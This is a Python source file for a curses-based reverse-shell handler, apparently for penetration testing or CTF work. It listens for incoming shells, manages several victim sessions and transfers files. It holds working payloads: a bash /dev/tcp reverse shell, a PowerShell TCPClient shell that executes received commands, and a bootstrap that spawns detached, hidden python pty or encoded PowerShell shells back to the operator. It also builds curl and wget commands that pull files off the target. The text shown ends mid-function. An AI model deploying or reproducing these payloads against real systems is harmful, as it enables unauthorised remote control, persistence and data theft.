#!/usr/bin/env python3
"""revshell TUI — listener + interactive shell in one curses screen.

The TUI owns the TCP listener itself (no socat needed) and keeps a set of
sessions instead of a single pty. Every accepted connection is a session; the
newest live one is active. File transfers go through the built-in HTTP file
server (fast, no base64) with a base64-through-the-shell fallback.

Stability: when a raw shell connects on the payload port, the TUI immediately
sends a bootstrap command that launches a *detached* pty shell back to a second
port (the stable port), then switches to it. If the original payload dies
(webshell timeout, parent killed, Ctrl-C on the launcher) the detached shell
survives and the TUI keeps working. Disable with Ctrl+S or `--no-stable`.

Control mode keys (all Ctrl):
  Ctrl+L  linux bash payload (fresh ports, listeners up, auto-enters shell mode)
  Ctrl+W  windows powershell payload
  Ctrl+P  change port (prompt; sessions are dropped)
  Ctrl+C  copy payload to clipboard
  Ctrl+R  check/restore listeners (never kills live sessions)
  Ctrl+D  download a remote file via the HTTP file server (base64 fallback)
  Ctrl+U  upload a local file via the HTTP file server (base64 fallback)
  Ctrl+T  stabilise the active session now (detached pty shell)
  Ctrl+S  toggle automatic stabilisation (on by default)
  Ctrl+N  switch to the next session
  Ctrl+Q  quit (listeners and sessions die too)
Shell mode:
  typing goes into a local input line at the bottom: ←/→ move the cursor,
  Backspace/Delete edit, Ctrl+A/E home/end, Ctrl+W delete word, Ctrl+K kill to
  end, ↑/↓ recall previous commands, Tab completes the last token (remote path
  completion via compgen on linux shells, history fallback), Enter sends.
  Ctrl+C sends SIGINT (cancels the running command on pty shells; the detached
  shell normally is one). Ctrl+L clears the remote screen. Ctrl+D download,
  Ctrl+U upload. Ctrl+O scroll mode, Ctrl+] back to control mode.
Scroll mode:
  ↑/↓/←/→/PgUp/PgDn/Home/End scroll; q/Esc/Ctrl+O return to the shell;
  Ctrl+C sends SIGINT and returns; Ctrl+] control mode.

CLI bridge: while the TUI runs it serves a unix socket (.cli.sock) so
  `./cli 'cmd'` can send a command into the connected shell from another
  terminal and print its output back (see reverseshell/cli).
Multiple instances: `./shell NAME` serves its own socket (.cli-NAME.sock), its
  own ports and its own HTTP server — run one per target; `./cli -s NAME 'cmd'`
  targets that instance. Plain `./shell` (no name) keeps the old .cli.sock.
Bridge verbs beyond plain commands: @status @ping @sigint @stabilize @cancel
  @dl @ul, plus @cwd [path] (per-instance working dir, prefixed to every
  command), @run_b64 <b64> / @run_async <cmd> / @run_async_b64 <b64> /
  @job <id> — multi-line scripts travel as one base64 line (the bridge is
  line-based, verbatim heredocs would jam the queue) and async runs answer
  immediately with a job id whose output is polled via @job.
"""
import base64
import curses
import os
import re
import secrets
import select
import shutil
import socket
import subprocess
import sys
import textwrap
import threading
import time
import urllib.parse
from collections import deque
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

DIR = os.path.dirname(os.path.abspath(__file__))
STATE = os.path.join(DIR, ".last_port")
HSTATE = os.path.join(DIR, ".http_port")
PAYLOADS = os.path.join(DIR, "payloads")
DOWNLOADS = os.path.join(DIR, "downloads")
BRIDGE = os.path.join(DIR, ".cli.sock")

# markers emitted by the detached bootstrap payload
MARK_STABLE = "__RS_STABLE__"
MARK_STABLE_NOPTY = "__RS_STABLE_NOPTY__"
MARK_BOOT = "__RS_BOOT__"

PS_PAYLOAD = (
    "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('__IP__',__PORT__);"
    "$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};"
    "while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){"
    ";$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);"
    "$sendback = (iex $data 2>&1 | Out-String );"
    "$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
    "$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
    "$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\""
)
BASH_PAYLOAD = "bash -c 'bash -i >& /dev/tcp/__IP__/__PORT__ 0>&1'"

HELP_CTRL = ("Ctrl+L linux  Ctrl+W win  Ctrl+P port  Ctrl+C copy  Ctrl+R check"
             "  Ctrl+D dl  Ctrl+U ul  Ctrl+T stabilise  Ctrl+S auto  Ctrl+N next  Ctrl+Q quit")
HELP_SHELL = ("SHELL — ←/→ edit · ↑/↓ history · Tab complete · Enter send"
              "  ·  Ctrl+C SIGINT · Ctrl+D dl · Ctrl+U ul · Ctrl+O scroll · Ctrl+] control")
HELP_SCROLL = "SCROLL — ↑/↓ ←/→ PgUp/PgDn Home/End · q/Esc/Ctrl+O back · Ctrl+C SIGINT · Ctrl+] control"

SPECIAL_KEYS = {
    curses.KEY_UP: b"\x1b[A", curses.KEY_DOWN: b"\x1b[B",
    curses.KEY_RIGHT: b"\x1b[C", curses.KEY_LEFT: b"\x1b[D",
    curses.KEY_HOME: b"\x1b[H", curses.KEY_END: b"\x1b[F",
    curses.KEY_DC: b"\x1b[3~", curses.KEY_NPAGE: b"\x1b[6~",
    curses.KEY_PPAGE: b"\x1b[5~", curses.KEY_BTAB: b"\x1b[Z",
}

# output patterns that mean the target's HTTP client is missing/broken —
# triggers the base64 fallback
HTTP_FAIL_PATTERNS = (
    "command not found", "not recognized as", "no such file or directory",
    "could not resolve", "couldn't resolve", "failed to connect",
    "unable to connect", "connection refused", "network is unreachable",
    "curl: (", "wget: ", "is not recognized", "cannot find path",
    "operation timed out", "name or service not known", ": not found",
)


def sh(cmd):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True).stdout.strip()


def detect_ip():
    for cand in ("tun0", "tun1", "tun2", "tap0", "wg0"):
        out = sh(f"ip -4 -o addr show {cand} 2>/dev/null")
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/", out)
        if m:
            return m.group(1), cand
    out = sh("ip -4 -o addr 2>/dev/null")
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 4 and re.match(r"^(tun|tap|wg)", parts[1]):
            return parts[3].split("/")[0], parts[1]
    route = sh("ip -4 route get 1.1.1.1 2>/dev/null")
    m = re.search(r"dev (\S+)", route)
    s = re.search(r"src (\S+)", route)
    return (s.group(1) if s else "127.0.0.1"), (m.group(1) if m else "?")


def port_free(port):
    s = socket.socket()
    try:
        s.bind(("0.0.0.0", port))
        return True
    except OSError:
        return False
    finally:
        s.close()


def _next_free(state_file, start):
    last = start
    if os.path.exists(state_file):
        try:
            last = int(open(state_file).read().strip())
        except ValueError:
            pass
    port = last + 1
    for _ in range(300):
        if port_free(port):
            break
        port += 1
    open(state_file, "w").write(str(port))
    return port


def fresh_port():
    return _next_free(STATE, 4443)


def fresh_http_port():
    return _next_free(HSTATE, 8080)


class HttpHandler(BaseHTTPRequestHandler):
    """File drop/pull server.

    URLs are token-scoped: /<token>/<basename>.
      PUT/POST -> download transfer: body saved to the waiting transfer's path
      GET      -> upload transfer: serves the staged local file
    Any other token or direction is a 404, so stray requests cannot write files
    or read arbitrary paths.
    """

    server_version = "revshell"
    protocol_version = "HTTP/1.0"

    def log_message(self, fmt, *args):
        pass                      # keep the TUI's stderr clean

    @property
    def app(self):
        return getattr(self.server, "app", None)

    def _route(self, direction):
        app = self.app
        if app is None:
            return None
        path = urllib.parse.urlsplit(self.path).path
        parts = [p for p in path.split("/") if p]
        if len(parts) < 2:
            return None
        return app.http_route(parts[0], direction)

    def _read_body(self, x):
        """Stream the request body to x['out']; returns bytes written."""
        app = self.app
        tmp = x["out"] + ".part"
        try:
            length = int(self.headers.get("Content-Length", 0) or 0)
        except ValueError:
            length = 0
        total = length or None
        got = 0
        last_note = 0.0
        app.note_http_event(("start", x))
        with open(tmp, "wb") as f:
            while True:
                if length:
                    want = min(65536, length - got)
                    if want <= 0:
                        break
                    chunk = self.rfile.read(want)
                else:                     # no length: read until the client closes
                    chunk = self.rfile.read(65536)
                if not chunk:
                    break
                f.write(chunk)
                got += len(chunk)
                now = time.time()
                if now - last_note > 0.2:
                    last_note = now
                    app.note_http_event(("progress", x, got, total))
            f.flush()
            os.fsync(f.fileno())
        if length and got != length:
            try:
                os.unlink(tmp)
            except OSError:
                pass
            raise OSError(f"short body: {got}/{length}")
        os.replace(tmp, x["out"])
        app.note_http_event(("progress", x, got, total))
        app.note_http_event(("done", x, "put", x["out"], got))
        return got

    def do_PUT(self):
        x = self._route("dl")
        if x is None:
            self.send_error(404)
            return
        try:
            self._read_body(x)
        except OSError as exc:
            self.app.note_http_event(("error", x, f"upload failed: {exc}"))
            self.send_error(500)
            return
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"OK")

    def do_POST(self):
        self.do_PUT()

    def do_GET(self):
        x = self._route("ul")
        stage = x.get("stage_path") if x else None
        if not x or not stage or not os.path.isfile(stage):
            self.send_error(404)
            return
        total = os.path.getsize(stage)
        self.app.note_http_event(("start", x))
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(total))
        self.end_headers()
        sent = 0
        last_note = 0.0
        try:
            with open(stage, "rb") as f:
                while True:
                    chunk = f.read(65536)
                    if not chunk:
                        break
                    self.wfile.write(chunk)
                    sent += len(chunk)
                    now = time.time()
                    if now - last_note > 0.2:
                        last_note = now
                        self.app.note_http_event(("progress", x, sent, total))
        except OSError as exc:
            self.app.note_http_event(("error", x, f"target aborted the fetch: {exc}"))
            return
        self.app.note_http_event(("progress", x, sent, total))
        self.app.note_http_event(("done", x, "get", stage, sent))


class Session:
    """One accepted TCP connection and its scrollback."""
    _seq = 0

    def __init__(self, sock, addr, primary):
        Session._seq += 1
        self.id = Session._seq
        self.sock = sock
        self.addr = addr
        self.primary = primary
        self.t0 = time.time()
        self.last_rx = self.t0
        self.alive = True
        self.stable = not primary
        self.pty = False
        self.bootstrapped = False
        self.boot_t = 0.0
        self.note = ""
        self.rx = 0
        self.tx = 0
        self.out = deque(maxlen=5000)
        self.pending = ""
        self.outbuf = b""

    @property
    def label(self):
        host = self.addr[0] if self.addr else "?"
        return f"#{self.id} {host}:{self.addr[1]}" if self.addr else f"#{self.id}"

    @property
    def state(self):
        if not self.alive:
            return "dead"
        return "stable" if self.stable else "raw"

    def send(self, data):
        if not self.alive:
            return False
        if len(self.outbuf) + len(data) > 8 * 1024 * 1024:
            self.close()
            self.note = "send buffer overflow"
            return False
        self.outbuf += data
        self.tx += len(data)
        return True

    def send_line(self, line):
        """Send a command line with the terminator this session expects.

        A pty needs CR; a raw socket (bash -i over /dev/tcp, PowerShell stream)
        only sees a line break on LF.
        """
        return self.send(line.encode() + (b"\r" if self.pty else b"\n"))

    def close(self, note=""):
        if not self.alive:
            return
        self.alive = False
        if note:
            self.note = note
        try:
            self.sock.close()
        except OSError:
            pass


class App:
    def __init__(self, std, name=None, auto_stable=True, allow_http=True):
        self.std = std
        self.name = name
        self.bridge = os.path.join(DIR, f".cli-{name}.sock") if name else BRIDGE
        self.ip, self.iface = detect_ip()
        self.auto_stable = auto_stable
        self.allow_http = allow_http
        self.kind = None
        self.port = None
        self.stable_port = None
        self.payload = ""
        self.path = None
        self.msg = ""
        self.msg_until = 0
        self.mode = "control"          # control | shell
        self.scroll = 0                # 0 = follow bottom; N = N lines up
        self.scroll_mode = False
        self.avail = 20                # visible body lines (updated in draw)
        self.capture = None            # in-flight marker capture (download/tab)
        self.xfer = None               # unified file transfer (http or base64)
        self.pending = ""              # kept for compatibility (active session)
        self.line = ""                 # local input line (shell mode)
        self.cpos = 0                  # cursor index within self.line
        self.history = []              # sent lines — ↑/↓ recall
        self.hist_idx = None
        self._tab = None               # in-flight Tab completion token
        self._tab_state = None         # history-completion cycling state
        self.listener = None           # primary TCP listener (payload port)
        self.stable_listener = None    # detached-shell listener (stable port)
        self.sessions = []             # Session objects (newest last)
        self.active = None             # Session shown/typed into
        self.colors = False
        self.cli_srv = None            # CLI bridge listener (.cli.sock)
        self.cli_clients = []          # connected CLI clients
        self.cli_run = None            # in-flight CLI command (output capture)
        self.cli_queue = deque()       # CLI commands waiting for the shell
        self.cli_tmo = 30              # capture timeout for the next CLI cmd
        self.jobs = {}                 # async job id -> record (exec_async)
        self._job_seq = 0
        self.cwd = ""                  # per-instance working dir for CLI cmds
        self.http_srv = None           # HTTP file server (push/pull)
        self.http_port = None
        self.http_events = deque()     # handler-thread -> TUI events
        self.http_lock = threading.Lock()
        self.http_stage = None         # backwards-compatible alias (unused)
        self.bridge_owned = False
        self._last_sig = None          # last drawn frame signature (see _sig)

    # ---- colours ----
    def init_colors(self):
        try:
            curses.start_color()
            curses.use_default_colors()
            curses.init_pair(1, curses.COLOR_CYAN, -1)
            curses.init_pair(2, curses.COLOR_GREEN, -1)
            curses.init_pair(3, curses.COLOR_YELLOW, -1)
            curses.init_pair(4, curses.COLOR_RED, -1)
            curses.init_pair(5, curses.COLOR_WHITE, curses.COLOR_BLUE)
            curses.init_pair(6, curses.COLOR_BLACK, curses.COLOR_GREEN)
            curses.init_pair(7, curses.COLOR_BLACK, curses.COLOR_YELLOW)
            curses.init_pair(8, curses.COLOR_MAGENTA, -1)
            self.colors = True
        except curses.error:
            self.colors = False

    def attr(self, name):
        pairs = {"title": 5, "ok": 2, "warn": 3, "bad": 4, "shell": 6,
                 "ctrl": 7, "info": 1, "dim": 0}
        if not self.colors or name not in pairs or not pairs[name]:
            return 0
        return curses.color_pair(pairs[name])

    def _put(self, row, col, text, pair=None, bold=False):
        h, w = self.std.getmaxyx()
        if row < 0 or row >= h or col < 0 or col >= w - 1 or not text:
            return col
        room = max(w - 1 - col, 0)
        seg = text[:room]
        a = self.attr(pair) if pair else 0
        if bold:
            a |= curses.A_BOLD
        try:
            self.std.addnstr(row, col, seg, room, a)
        except curses.error:
            pass
        return col + len(seg)

    # ---- listeners (owned by the TUI; accept many sessions) ----
    @staticmethod
    def _bind(port):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", port))
        s.listen(16)
        s.setblocking(False)
        return s

    def stop_listener(self):
        for sess in list(self.sessions):
            sess.close()
        self.sessions.clear()
        self.active = None
        for attr in ("listener", "stable_listener"):
            s = getattr(self, attr, None)
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass
                setattr(self, attr, None)

    def start_listener(self, port):
        self.stop_listener()
        self.port = port
        try:
            self.listener = self._bind(port)
        except OSError as exc:
            self.listener = None
            self.flash(f"port {port} unavailable: {exc}")
            return False
        self.stable_port = None
        for _ in range(8):
            cand = fresh_port()
            if cand == port:
                continue
            try:
                self.stable_listener = self._bind(cand)
                self.stable_port = cand
                break
            except OSError:
                continue
        return True

    def restart(self):
        if self.port is None:
            self.flash("no listener yet — Ctrl+L or Ctrl+W first")
            return
        missing = []
        if self.listener is None:
            missing.append((self.port, "listener"))
        if self.stable_port is None or self.stable_listener is None:
            missing.append((self.stable_port, "stable listener"))
        if not missing:
            self.flash(f"listeners up :{self.port}"
                       + (f" → :{self.stable_port}" if self.stable_port else ""))
            return
        # re-bind only the dead listener(s) so live sessions survive
        ok = True
        if self.listener is None:
            try:
                self.listener = self._bind(self.port)
            except OSError as exc:
                ok = False
                self.flash(f"listener :{self.port} failed: {exc}")
        if self.stable_port and self.stable_listener is None:
            try:
                self.stable_listener = self._bind(self.stable_port)
            except OSError:
                ok = False
        self.flash(f"listener restored :{self.port}" if ok else "listener restore failed")

    # ---- sessions ----
    def _trim_sessions(self):
        if len(self.sessions) > 12:
            # drop the oldest dead sessions first
            dead = [s for s in self.sessions if not s.alive]
            for s in dead[:max(len(self.sessions) - 12, 0)]:
                if s in self.sessions:
                    self.sessions.remove(s)
        while len(self.sessions) > 16:
            victim = next((s for s in self.sessions if not s.alive), self.sessions[0])
            if victim is self.active and len([x for x in self.sessions if x.alive]) == 0:
                break
            victim.close()
            self.sessions.remove(victim)

    def _accept(self):
        for listener, primary in ((self.listener, True),
                                  (self.stable_listener, False)):
            if listener is None:
                continue
            for _ in range(8):
                try:
                    conn, addr = listener.accept()
                except (BlockingIOError, InterruptedError):
                    break
                except OSError:
                    break
                conn.setblocking(False)
                try:
                    conn.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except OSError:
                    pass
                sess = Session(conn, addr, primary)
                self.sessions.append(sess)
                self._trim_sessions()
                if not primary:
                    sess.stable = True
                    self._set_active(sess)
                    self.flash(f"stable shell #{sess.id} from {addr[0]} "
                               f"on :{self.stable_port}")
                else:
                    host = addr[0]
                    if self.active is None or not self.active.alive:
                        self._set_active(sess)
                        self.flash(f"shell #{sess.id} from {host} — stabilising …")
                    else:
                        self.flash(f"shell #{sess.id} from {host} connected "
                                   f"(Ctrl+N to switch)")

    def _set_active(self, sess):
        if sess is not self.active:
            self.scroll = 0
            self.scroll_mode = False
        self.active = sess
        if sess.alive:
            self.mode = "shell"

    def _mark_dead(self, sess, note):
        if not sess.alive:
            return
        sess.close(note)
        if self.cli_run is not None and self.cli_run.get("session") is sess:
            self._cli_flush("(shell disconnected — partial output)")
        if (self.xfer is not None and self.xfer.get("session") is sess
                and self.xfer.get("stage") == "b64"):
            self._finish_transfer(False, "ERR shell disconnected during transfer")
        if self.active is sess:
            alive = [s for s in self.sessions if s.alive]
            if alive:
                self._set_active(alive[-1])
                self.flash(f"{sess.label} disconnected — switched to "
                           f"{self.active.label}")
            else:
                self.flash(f"{sess.label} disconnected — waiting for reconnect")

    def cycle_session(self):
        pool = [s for s in self.sessions if s.alive] or self.sessions
        if len(pool) < 2:
            self.flash("only one session")
            return
        try:
            idx = pool.index(self.active)
        except ValueError:
            idx = -1
        nxt = pool[(idx + 1) % len(pool)]
        if self.xfer is not None and self.xfer.get("stage") == "b64":
            self._finish_transfer(False, "ERR cancelled: session switched")
        self._set_active(nxt)
        self.flash(f"session {nxt.label} [{idx + 1 if idx >= 0 else '?'}→"
                   f"{(pool.index(nxt) + 1)}/{len(pool)}] {nxt.state}")

    def _flush_session(self, sess):
        while sess.outbuf and sess.alive:
            try:
                n = sess.sock.send(sess.outbuf)
            except (BlockingIOError, InterruptedError):
                return
            except OSError as exc:
                self._mark_dead(sess, f"send failed: {exc}")
                return
            if n <= 0:
                self._mark_dead(sess, "connection closed")
                return
            sess.outbuf = sess.outbuf[n:]

    def _poll_sessions(self):
        for sess in list(self.sessions):
            if not sess.alive:
                continue
            self._flush_session(sess)
            for _ in range(16):
                try:
                    data = sess.sock.recv(65536)
                except (BlockingIOError, InterruptedError):
                    break
                except OSError as exc:
                    self._mark_dead(sess, f"recv failed: {exc}")
                    break
                if not data:
                    self._mark_dead(sess, "closed by remote")
                    break
                self._feed(sess, data)

    def _clean_text(self, text):
        text = re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]", "", text)   # CSI
        text = re.sub(r"\x1b\][^\x07]*\x07", "", text)       # OSC
        text = re.sub(r"\x1b[=>]", "", text)
        text = text.replace("\r\n", "\n").replace("\r", "")
        # keep \n, \t and \x08 (backspace echo); drop the rest
        return re.sub(r"[\x00-\x07\x0b-\x1f\x7f]", "", text)

    @staticmethod
    def _backspace(text):
        cleaned = ""
        for ch in text:
            cleaned = cleaned[:-1] if ch == "\x08" else cleaned + ch
        return cleaned

    def _feed(self, sess, data):
        sess.rx += len(data)
        sess.last_rx = time.time()
        text = self._clean_text(data.decode("utf-8", errors="replace"))
        buf = sess.pending + text
        parts = buf.split("\n")
        sess.pending = self._backspace(parts[-1])
        for line in parts[:-1]:
            self._line(sess, line)

    def _line(self, sess, line):
        s = line.strip()
        if s == MARK_STABLE:
            if not sess.stable:
                sess.stable = True
                if sess is self.active:
                    self.flash(f"#{sess.id} is stable (pty) — Ctrl+C cancels commands")
            sess.pty = True
            return
        if s == MARK_STABLE_NOPTY:
            sess.stable = True
            sess.pty = False
            if sess is self.active:
                self.flash(f"#{sess.id} stable but no pty (Ctrl+C may not cancel)")
            return
        if s == MARK_BOOT:
            if sess is self.active:
                self.flash("bootstrap launched — waiting for the stable shell …")
            return

        # captures / CLI runs / transfers are bound to the session they were
        # started on, so switching sessions never loses their output
        cap = self.capture
        if cap is not None and cap.get("session") is sess:
            self._capture_line(cap, s)
            return

        run = self.cli_run
        if run is not None and run.get("session") is sess:
            if not run["collecting"]:
                if s.endswith(run["start"]):
                    run["collecting"] = True
                return
            if run["end"] in s:
                pre = s.split(run["end"], 1)[0]
                if pre:
                    run["lines"].append(pre)
                self._cli_flush()
                return
            run["lines"].append(line)

        x = self.xfer
        if x is not None and x.get("session") is sess:
            if x.get("stage") == "http":
                low = s.lower()
                if any(p in low for p in HTTP_FAIL_PATTERNS):
                    self._schedule_fallback(x, "target HTTP client failed")
            elif x.get("dir") == "ul":
                b = x.get("b64") or {}
                if not b:
                    pass
                elif s == b.get("ack"):
                    b["waiting"] = False
                    b["last"] = time.time()
                    b["state"] = "send"
                    return
                elif s == b.get("ok"):
                    self._finish_b64_upload(x)
                    return
                elif s.isdigit() and len(s) < 16:
                    b["last_size"] = int(s)
                # with `stty -echo` the chunk commands are not echoed; if the
                # remote still echoes them, keep the huge lines out of scrollback
                if len(line) > 512:
                    return

        # the echoed bootstrap one-liner is enormous and useless in scrollback
        if MARK_BOOT in line and len(line) > 120:
            return
        sess.out.append(line)

    # ---- detached / stable shell bootstrap ----
    def linux_bootstrap_cmd(self):
        """One-liner sent to a freshly connected raw linux shell.

        It starts a *detached* reverse shell (setsid) on the stable port. Prefer
        python3 + pty.spawn (real pty → Ctrl+C works, survives parent death),
        then script(1), then a plain /dev/tcp shell (still detached, no pty).
        """
        ip, port = self.ip, self.stable_port
        py = (
            'import os,socket,pty,signal;'
            'signal.signal(signal.SIGINT,signal.SIG_DFL);'
            'signal.signal(signal.SIGQUIT,signal.SIG_DFL);'
            's=socket.socket();s.connect(("%s",%d));'
            'os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);'
            'os.write(1,b"%s\\n");os.environ["TERM"]="xterm-256color";'
            'pty.spawn(["/bin/bash","-i"])'
        ) % (ip, port, MARK_STABLE)
        py = py.replace("'", "'\\''")
        # `script` puts bash on a pty, so Ctrl+C works once SIGINT is reset
        # (env --default-signal); without that reset the inherited SIG_IGN
        # survives into the pty and Ctrl+C is a no-op (tested) -> mark nopty.
        script = (
            'exec 3<>/dev/tcp/%s/%d; echo %s >&3; '
            'script -qec "exec bash -i" /dev/null <&3 >&3 2>&3'
        ) % (ip, port, MARK_STABLE)
        script_nopty = (
            'exec 3<>/dev/tcp/%s/%d; echo %s >&3; '
            'script -qec "exec bash -i" /dev/null <&3 >&3 2>&3'
        ) % (ip, port, MARK_STABLE_NOPTY)
        plain = (
            'exec 3<>/dev/tcp/%s/%d; echo %s >&3; '
            'cat <&3 | bash -i >&3 2>&3'
        ) % (ip, port, MARK_STABLE_NOPTY)
        reset = "env --default-signal=INT,QUIT"
        # NB: a shell started as a background job inherits SIGINT=SIG_IGN, which
        # survives exec and makes Ctrl+C a no-op in the pty. Reset it in python
        # before forkpty; `env --default-signal` does the same for the shell-only
        # fallbacks (GNU coreutils).
        return (
            "( S=setsid; command -v setsid >/dev/null 2>&1 || S=; "
            "if command -v python3 >/dev/null 2>&1; then "
            "$S python3 -c '%s' </dev/null >/dev/null 2>&1 & "
            "elif %s true >/dev/null 2>&1; then "
            "$S %s bash -c '%s' </dev/null >/dev/null 2>&1 & "
            "elif command -v script >/dev/null 2>&1; then "
            "$S bash -c '%s' </dev/null >/dev/null 2>&1 & "
            "else $S bash -c '%s' </dev/null >/dev/null 2>&1 & "
            "fi; echo %s )"
        ) % (py, reset, reset, script, script_nopty, plain, MARK_BOOT)

    def win_bootstrap_cmd(self):
        ip, port = self.ip, self.stable_port
        inner = (
            "$c=New-Object System.Net.Sockets.TCPClient('%s',%d);"
            "$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};"
            "$w=New-Object System.IO.StreamWriter($s);$w.AutoFlush=$true;"
            "$w.WriteLine('%s');"
            "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
            "$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);"
            "$r=(iex $d 2>&1 | Out-String);$r+='PS '+(Get-Location).Path+'> ';"
            "$sb=[System.Text.Encoding]::ASCII.GetBytes($r);"
            "$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
        ) % (ip, port, MARK_STABLE_NOPTY)
        enc = base64.b64encode(inner.encode("utf-16-le")).decode()
        return (
            "Start-Process -FilePath powershell.exe -WindowStyle Hidden "
            "-ArgumentList '-NoProfile','-WindowStyle','Hidden',"
            "'-EncodedCommand','%s'; Write-Output %s"
        ) % (enc, MARK_BOOT)

    def bootstrap(self, sess, manual=False):
        if sess is None or not sess.alive:
            return "ERR no live session"
        if not sess.primary and sess.stable:
            return "ok already stable"
        if self.kind is None:
            return "ERR no payload kind selected (Ctrl+L / Ctrl+W)"
        if self.stable_port is None or self.stable_listener is None:
            return "ERR stable listener is not up"
        if sess.bootstrapped and not manual:
            return "ok already bootstrapped"
        sess.bootstrapped = True
        sess.boot_t = time.time()
        cmd = (self.linux_bootstrap_cmd() if self.kind == "linux"
               else self.win_bootstrap_cmd())
        sess.send_line(cmd)
        self.flash(f"#{sess.id}: launching detached shell on :{self.stable_port}")
        return f"ok bootstrapping #{sess.id} on :{self.stable_port}"

    def _bootstrap_tick(self):
        if not self.auto_stable or self.kind is None:
            return
        now = time.time()
        for sess in list(self.sessions):
            if (sess.alive and sess.primary and not sess.bootstrapped
                    and now - sess.t0 > 0.35):
                self.bootstrap(sess)

    # ---- HTTP file server ----
    def start_http(self):
        if not self.allow_http:
            self.flash("HTTP file server disabled (--no-http) — using base64")
            return False
        if self.http_srv is not None:
            return True
        port = fresh_http_port()
        srv = None
        for bind in (self.ip, "0.0.0.0"):
            try:
                srv = ThreadingHTTPServer((bind, port), HttpHandler)
                break
            except OSError:
                srv = None
        if srv is None:
            self.flash(f"HTTP file server: port {port} unavailable")
            return False
        srv.app = self
        srv.daemon_threads = True      # a stuck handler must not block shutdown
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.http_srv = srv
        self.http_port = port
        return True

    def stop_http(self):
        if self.http_srv is not None:
            try:
                self.http_srv.shutdown()
            except Exception:
                pass
            try:
                self.http_srv.server_close()
            except Exception:
                pass
            self.http_srv = None

    def note_http_event(self, ev):
        with self.http_lock:
            if len(self.http_events) > 2000:     # never let a stuck reader grow
                self.http_events.clear()
            self.http_events.append(ev)

    def http_route(self, token, direction):
        x = self.xfer
        if x is None or x.get("stage") != "http":
            return None
        if x.get("token") != token or x.get("dir") != direction:
            return None
        return x

    def _drain_http_events(self):
        while True:
            with self.http_lock:
                if not self.http_events:
                    return
                ev = self.http_events.popleft()
            kind = ev[0]
            x = ev[1]
            if x is not self.xfer:
                continue
            if kind == "start":
                x["started"] = True
                x["last"] = time.time()
            elif kind == "progress":
                x["got"], x["total"] = ev[2], ev[3]
                x["last"] = time.time()
            elif kind == "done":
                _, _, what, path, size = ev
                x["last"] = time.time()
                if what == "put" and x["dir"] == "dl":
                    self._finish_transfer(True, f"saved {size} bytes -> {path}")
                elif what == "get" and x["dir"] == "ul":
                    self._finish_transfer(
                        True, f"target fetched {size} bytes -> {x['dest']}")
            elif kind == "error":
                self._finish_transfer(False, f"ERR {ev[2]}")

    def _http_push_cmd(self, remote, token, base):
        url = (f"http://{self.ip}:{self.http_port}/{token}/"
               f"{urllib.parse.quote(base)}")
        if self.kind == "win":
            return f"Invoke-RestMethod -Method Put -Uri '{url}' -InFile '{remote}'"
        return (f"curl -sS -T '{remote}' '{url}' "
                f"|| wget -q --post-file='{remote}' '{url}'")

    def _http_pull_cmd(self, token, base, dest):
        url = (f"http://{self.ip}:{self.http_port}/{token}/"
               f"{urllib.parse.quote(base)}")
        if self.kind == "win":
            return (f"Invoke-WebRequest -Uri '{url}' -OutFile '{dest}' "
                    f"-UseBasicParsing")
        return (f"curl -sS -o '{dest}' '{url}' "
                f"|| wget -q -O '{dest}' '{url}'")

    # ---- unified file transfer engine ----
    def _shell_for_xfer(self):
        sess = self.active
        return sess if (sess is not None and sess.alive) else None

    def _unique_out(self, base):
        os.makedirs(DOWNLOADS, exist_ok=True)
        base = os.path.basename(base) or "download.bin"
        out, n = os.path.join(DOWNLOADS, base), 1
        stem, ext = os.path.splitext(base)
        while os.path.exists(out):
            out = os.path.join(DOWNLOADS, f"{stem}.{n}{ext}")
            n += 1
        return out

    def _fail_start(self, client, msg):
        if client is not None:
            self._cli_send(client, msg + "\n")
            self._cli_drop(client)
        else:
            self.flash(msg.replace("ERR ", ""))
        return False

    def _send_to(self, sess, cmd):
        if sess is not None and sess.alive:
            sess.send_line(cmd)

    def begin_download(self, remote, client=None, timeout=None):
        sess = self._shell_for_xfer()
        if sess is None:
            return self._fail_start(client, "ERR no connected shell")
        if self.xfer is not None or self.capture is not None:
            return self._fail_start(client, "ERR busy: a transfer is already running")
        remote = remote.strip()
        if not remote:
            return self._fail_start(client, "ERR empty remote path")
        base = os.path.basename(remote.strip("'\"").replace("\\", "/").rstrip("/"))
        base = base or "download.bin"
        token = secrets.token_hex(8)
        tmo = timeout or (self.cli_tmo if client is not None else 300)
        self.cli_tmo = 30
        x = {
            "dir": "dl", "stage": "http", "client": client, "session": sess,
            "token": token, "remote": remote, "base": base,
            "out": self._unique_out(base), "t0": time.time(),
            "last": time.time(), "got": 0, "total": None, "started": False,
            "fallback": False, "fallback_at": 0.0, "grace": 7.0,
            "idle": 45.0, "timeout": tmo, "b64": None,
        }
        self.xfer = x
        if self.start_http():
            self._send_to(sess, self._http_push_cmd(remote, token, base))
            self.flash(f"HTTP download: {remote}")
        else:
            self._schedule_fallback(x, "HTTP server unavailable", delay=0)
        return True

    def begin_upload(self, local, dest=None, client=None, timeout=None):
        sess = self._shell_for_xfer()
        if sess is None:
